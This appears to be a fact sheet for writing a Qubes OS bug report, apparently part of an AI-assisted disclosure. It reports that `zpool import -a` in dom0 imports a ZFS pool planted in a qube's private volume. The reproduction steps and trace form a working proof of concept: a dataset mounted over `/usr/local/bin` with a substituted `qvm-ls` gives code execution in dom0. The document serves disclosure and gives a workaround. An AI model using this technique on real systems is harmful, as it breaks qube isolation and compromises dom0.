# Fact sheet: issue for QubesOS/qubes-issues

Every fact below comes from the run logs named in brackets; nothing else may be claimed. Placement: V = visible text,
F = inside the one fold, X = leave out.

## Fixed parts

- Title (fixed, do not change, do not repeat it in the body): `zpool import -a` in dom0 imports a ZFS pool from a qube's volume [sec:mid]
- Template: "Bug report (Markdown template)". Use exactly these six headings, in this order, and no others:
  `### Qubes OS release`, `### Brief summary`, `### Steps to reproduce`, `### Expected behavior`, `### Actual behavior`, `### Additional information`.
- Placeholder that stays as it is: PROOF_URL (the proof page, filled in when it is published). The issue has no PR
  pointer: it is posted first, and the PR's `Fixes QubesOS/qubes-issues#N` line links the two (as for
  QubesOS/qubes-issues#11418), so the issue needs no edit after the PR is open (decision 17 Dec, lane A2).
- Last line of the text, exactly: Written with AI assistance: AI models found and reproduced the problem and wrote this text, and nothing was checked by hand.
  (An issue's sentence needs no model names; the proof page lists the model of each step.)

## Qubes OS release (V)

Qubes OS 4.3.2, with zfs 2.4.4-1 and 2.4.5-1 in dom0 [10-issue-repro.log line 2; 20-arm-1-stock.log line 2].

## Security grounds (V, they open the Brief summary, before any command or code name)

- Who: a compromised qube (any qube; it needs nothing beyond write access to its own private volume).
- What it controls: the contents of its own private volume. It can write a ZFS pool there.
- Effect across the boundary: when the user runs `zpool import -a` in dom0, dom0 imports that pool and mounts the
  pool's datasets at the mount points the pool names. A dataset mounted over `/usr/local/bin` made the dom0 user's next
  `qvm-ls` run a script from the qube. That is code execution in dom0.
- Precondition: ZFS installed in dom0, which is opt-in (`qubes-dom0-update zfs zfs-dkms`), and the user running
  `zpool import -a` there, for example to import a backup pool. The qube may be halted.
- What was shown: on Qubes OS 4.3.2 with zfs 2.4.4-1, a halted qube on the default LVM pool. `zpool import` listed pool
  `evil` on the qube's private LV, `zpool import -a` imported it, `findmnt` showed `evil/bin` on `/usr/local/bin`,
  and the dom0 user's `qvm-ls` printed `this qvm-ls comes from test-vm` [10-issue-repro.log lines 23-43].
- Keep the Brief summary to these grounds, once each, in three or four short sentences. It doesn't explain the mechanism:
  the pull request does that.

## Steps to reproduce (V, numbered, commands exactly as written here; they are the ones that ran, as the dom0 user)

1. Install ZFS in dom0 with `sudo qubes-dom0-update zfs zfs-dkms`, then run `sudo modprobe zfs`.
2. Create a qube: `qvm-create --label red --prop netvm='' test-vm`
3. In dom0, build a small pool with a dataset that mounts at `/usr/local/bin`, to stand in for a pool that the qube
   builds itself:
   ```
   truncate -s 128M /tmp/pool.img
   loop=$(sudo losetup -f --show /tmp/pool.img)
   sudo zpool create -o cachefile=none -R /mnt/build evil $loop
   sudo zfs create -o mountpoint=/usr/local/bin evil/bin
   printf '#!/bin/sh\necho "this qvm-ls comes from test-vm" >&2\nexec /usr/bin/qvm-ls "$@"\n' | sudo tee /mnt/build/usr/local/bin/qvm-ls >/dev/null
   sudo chmod 755 /mnt/build/usr/local/bin/qvm-ls
   sudo zpool export evil
   sudo losetup -d $loop
   ```
4. Write the image to the qube's private volume from inside the qube, delete the copy in dom0, and shut the qube down:
   ```
   qvm-run -p -u root test-vm 'cat > /dev/xvdb' < /tmp/pool.img
   rm /tmp/pool.img
   qvm-shutdown --wait test-vm
   ```
5. Run `sudo zpool import`, then `sudo zpool import -a`.
6. In a new dom0 terminal, run `findmnt /usr/local/bin` and `qvm-ls --raw-list | head -1`. (A new terminal, because a
   shell that ran `qvm-ls` before keeps using `/usr/bin/qvm-ls`. The traced run used a fresh login shell. X since A2
   round 1: the reason stays out of the text, the reader skimmed it; the step says "new".)
7. Clean up with `sudo zpool export evil` and `qvm-remove -f test-vm`.

X: the run also raised the test qube's `qrexec_timeout` for a slow test system; that is not a step.
X: no other cleanup command (an earlier draft had `rmdir /mnt/build`, which fails because ZFS leaves directories there).

## Expected behavior (V, one line)

`zpool import` skips qube volumes, as LVM in dom0 does since QSB-078. Link QSB-078 to
https://github.com/QubesOS/qubes-secpack/blob/main/QSBs/qsb-078-2022.txt (its text: "the LVM fails to ignore devices that
are controlled by other qubes. This exposes the LVM metadata parser in dom0 to untrusted data").

## Actual behavior (V, one line, in words; the output goes in the fold)

The qube's pool is listed and imported, its dataset covers `/usr/local/bin`, and `qvm-ls` in dom0 runs the qube's script.

## Additional information (V, short paragraphs, in this order)

1. Even the plain listing, `zpool import` without `-a`, makes the dom0 kernel load the qube's pool configuration
   [ZFS debug log: `spa_tryimport: importing guestpool`, `spa_load(guestpool, config untrusted)`; proof page].
2. On the tested system a reboot imported only the host pool from the cache file, not the qube's pool
   [verification/logs/07-after-boot-2.log lines 20-22]. So a normal boot is not a path; the user's `zpool import -a` is.
3. Workaround: search only the persistent device links, for example `sudo zpool import -d /dev/disk/by-id`. Qubes OS
   creates no such links for qube volumes [verification/logs/09a-byid.log: 0 links to qube LVs or zvols]. In the tests,
   with the test qubes halted, this search listed the user's pools on a disk, a LUKS mapping and an LV, and none of the
   pools the qubes wrote [20-arm-1-stock.log section 1]. Pools on zvols have no such links, so this search doesn't find
   them. Say "lists"; it was not run as an import.
5. The logs, also for zfs 2.4.5-1, for qubes on a ZFS storage pool and for running qubes, are at PROOF_URL. (Make it a
   full sentence.)

Then one fold, after paragraph 5:

`<details><summary>Trace of steps 4 to 6 (Qubes OS 4.3.2, zfs 2.4.4-1)</summary>`, a blank line, then exactly this code block (verbatim, do not change a character), a blank line, `</details>`:

```
+ qvm-run -p -u root test-vm 'cat > /dev/xvdb'
+ rm /tmp/pool.img
+ qvm-shutdown --wait test-vm
+ sudo zpool import
  pool: evil
    id: 7590912662264909213
 state: ONLINE
action: The pool can be imported using its name or numeric identifier.
config:

	evil                                ONLINE
	  qubes_dom0-vm--test--vm--private  ONLINE
+ sudo zpool import -a
+ sudo zpool status evil
+ grep -A1 -E '^\s+evil '
	evil                                ONLINE       0     0     0
	  qubes_dom0-vm--test--vm--private  ONLINE       0     0     0
+ findmnt /usr/local/bin
TARGET         SOURCE   FSTYPE OPTIONS
/usr/local/bin evil/bin zfs    rw,relatime,xattr,noacl,casesensitive
+ qvm-ls --raw-list
+ head -1
this qvm-ls comes from test-vm
anon-whonix
```

(F) The trace comes from a script run with `set -x`, which prints each command with a `+`; it also ran `zpool status`.

## Leave out (X)

- How the bug was found, the audit, other runs, lab or host names, KSM, "nested".
- The cause in code terms (the PR explains it), the other volume types beyond the one sentence above, the patch.
- Any claim not listed here.
